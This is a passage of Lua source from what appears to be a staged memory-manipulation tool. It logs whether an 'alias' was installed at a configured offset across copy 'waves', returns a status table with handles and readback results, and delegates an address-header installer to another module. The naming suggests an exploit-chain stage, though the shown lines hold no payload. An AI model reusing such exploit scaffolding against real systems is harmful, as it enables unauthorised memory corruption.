            anchor = nil
        end

        log(str_format("ALIAS: %s offset=0x%x (%d waves) verdict=%s miss=%s",
            alias_installed and "OK" or "FAIL", config.ALIAS_OFFSET, total_waves,
            tostring(alias_verdict), tostring(alias_miss)))
        _G.S2_ALIAS_CONFIRMED = alias_installed
        return done({
            ok                              = true,
            aliasInstalled                  = alias_installed,
            candidateHandle                 = candidate_handle,
            primeHex                        = prime_hex,
            aliasControlHex                 = alias_ctrl_hex,
            aliasReadbackState              = alias_verdict,
            aliasReadbackMiss               = alias_miss,
            candidateCacheNeedsRetirement   = needs_retire,
            workerStateSafe                 = campaign_state.workerStateSafe,
            copyWavesTotal                  = total_waves,
        })
    end

    -- Shared NUL-terminated header installer (moved to s2_wavecore.lua).
    function M.install_address_header(rt, fs, setup, config, campaign_state, desired_bytes, stage_name, log_fn, should_stop)
        return WAVE.install_address_header(rt, fs, setup, config, campaign_state, desired_bytes,
            stage_name, log_fn, should_stop, M.analyze_wave)
    end
end

return W
